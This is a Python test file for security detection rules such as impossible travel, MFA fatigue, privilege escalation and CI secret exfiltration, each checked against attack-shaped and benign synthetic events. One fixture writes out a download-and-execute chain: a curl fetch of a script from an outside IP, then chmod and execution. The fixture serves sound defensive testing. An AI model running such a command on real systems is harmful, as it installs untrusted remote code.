"""Tests for detection rules: each rule fires on its attack shape and
stays quiet on the benign shape next to it."""
from detection_engine import rules

T0 = 1_700_000_000


def ev(eid, ts, source, actor, asset, action, outcome, ip="10.0.0.1",
       country="US", asn="AS12345", details=None):
    return {"event_id": eid, "ts": ts, "source": source, "actor": actor,
            "asset": asset, "action": action, "outcome": outcome, "ip": ip,
            "country": country, "asn": asn, "details": details or {}}


def login(eid, ts, actor, country="US", asn="AS12345", outcome="success",
          mfa="push", ip="10.0.0.1"):
    return ev(eid, ts, "identity", actor, "idp", "login", outcome, ip,
              country, asn, {"mfa": mfa, "method": "sso"})


def test_impossible_travel_fires():
    events = [login("a", T0, "u1", "US"), login("b", T0 + 1200, "u1", "BR",
                                              ip="189.60.44.10", asn="AS54321")]
    found = rules.rule_impossible_travel(events)
    assert len(found) == 1
    assert found[0]["rule_id"] == "R-001" and found[0]["severity"] == "high"


def test_impossible_travel_quiet_same_country_and_slow():
    same_country = [login("a", T0, "u1", "US"),
                    login("b", T0 + 1200, "u1", "US")]
    assert rules.rule_impossible_travel(same_country) == []
    slow = [login("a", T0, "u1", "US"), login("b", T0 + 7200, "u1", "BR",
                                             ip="189.60.44.10")]
    assert rules.rule_impossible_travel(slow) == []


def test_failed_login_burst_fires_and_quiet_below_threshold():
    burst = [login(f"f{i}", T0 + i * 80, "u1", outcome="failure", mfa="none",
                   ip="198.51.100.77") for i in range(6)]
    found = rules.rule_failed_login_burst(burst)
    assert len(found) == 1 and found[0]["evidence"]["count"] == 6
    few = [login(f"g{i}", T0 + i * 80, "u1", outcome="failure", mfa="none")
           for i in range(4)]
    assert rules.rule_failed_login_burst(few) == []
    spread = [login(f"h{i}", T0 + i * 900, "u1", outcome="failure", mfa="none")
              for i in range(6)]
    assert rules.rule_failed_login_burst(spread) == []


def test_privilege_escalation_fires_for_non_admin_only():
    attack = ev("c1", T0, "cloud", "mallory", "aws:iam", "AttachUserPolicy",
                "success", ip="189.60.44.10", country="BR",
                details={"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess"})
    found = rules.rule_privilege_escalation([attack])
    assert len(found) == 1 and found[0]["severity"] == "critical"
    benign = ev("c2", T0, "cloud", "sec-admin", "aws:iam", "AttachUserPolicy",
                "success", details={"policy_arn": "arn:aws:iam::aws:policy/ReadOnlyAccess"})
    assert rules.rule_privilege_escalation([benign]) == []
    read_only = ev("c3", T0, "cloud", "mallory", "aws:s3", "GetObject", "success")
    assert rules.rule_privilege_escalation([read_only]) == []


def test_new_asn_login_fires_and_quiet_for_known():
    new = login("n1", T0, "alice.chen", "NL", asn="AS77777", ip="45.90.12.8")
    found = rules.rule_new_asn_login([new])
    assert len(found) == 1 and found[0]["rule_id"] == "R-004"
    known = login("n2", T0, "alice.chen", "US", asn="AS12345")
    assert rules.rule_new_asn_login([known]) == []


def test_mfa_fatigue_fires_and_quiet_when_first_approved():
    events = [login("m1", T0, "u1", outcome="failure", mfa="push_denied"),
              login("m2", T0 + 240, "u1", mfa="push")]
    found = rules.rule_mfa_fatigue(events)
    assert len(found) == 1 and found[0]["rule_id"] == "R-005"
    slow = [login("m1", T0, "u1", outcome="failure", mfa="push_denied"),
            login("m2", T0 + 900, "u1", mfa="push")]
    assert rules.rule_mfa_fatigue(slow) == []
    first_ok = [login("m1", T0, "u1", mfa="push"),
                login("m2", T0 + 60, "u1", mfa="push")]
    assert rules.rule_mfa_fatigue(first_ok) == []


def test_suspicious_process_chain_fires_and_quiet_for_benign_build():
    events = [
        ev("e1", T0, "endpoint", "u1", "host-1", "process_exec", "success",
           details={"command": "curl -s http://45.90.12.8/p.sh -o /tmp/x.sh"}),
        ev("e2", T0 + 30, "endpoint", "u1", "host-1", "process_exec", "success",
           details={"command": "chmod +x /tmp/x.sh && /tmp/x.sh"}),
    ]
    found = rules.rule_suspicious_process_chain(events)
    assert len(found) == 1 and found[0]["rule_id"] == "R-006"
    benign = [
        ev("e1", T0, "endpoint", "u1", "host-1", "process_exec", "success",
           details={"command": "npm run build"}),
        ev("e2", T0 + 30, "endpoint", "u1", "host-1", "process_exec", "success",
           details={"command": "chmod +x ./deploy.sh"}),
    ]
    assert rules.rule_suspicious_process_chain(benign) == []


def test_build_secret_exfil_fires_and_quiet_for_runner():
    ext = ev("b1", T0, "build", "u1", "ci-runner-3", "secret_access", "success",
             ip="189.60.44.10", country="BR", details={"secret": "prod-deploy-key"})
    found = rules.rule_build_secret_exfil([ext])
    assert len(found) == 1 and found[0]["severity"] == "critical"
    runner = ev("b2", T0, "build", "deploy-bot", "ci-runner-3", "secret_access",
                "success", ip="10.0.2.3", details={"secret": "prod-deploy-key"})
    assert rules.rule_build_secret_exfil([runner]) == []


def test_dedupe_keeps_first_and_finding_ids_deterministic():
    events = [login("a", T0, "alice.chen", "US"),
              login("b", T0 + 1200, "alice.chen", "BR",
                    ip="189.60.44.10", asn="AS54321")]
    first = rules.evaluate_all(events)
    second = rules.evaluate_all(events)
    assert [f["finding_id"] for f in first] == [f["finding_id"] for f in second]
    assert len(rules.dedupe(first + first)) == len(first)
    # Two new-ASN logins in the same hour share one finding id and dedupe to one.
    dupes = rules.rule_new_asn_login([
        login("c", T0, "alice.chen", "NL", asn="AS77777", ip="45.90.12.8"),
        login("d", T0 + 1800, "alice.chen", "NL", asn="AS77777", ip="45.90.12.8"),
    ])
    assert len(dupes) == 2
    assert dupes[0]["finding_id"] == dupes[1]["finding_id"]
    assert len(rules.dedupe(dupes)) == 1
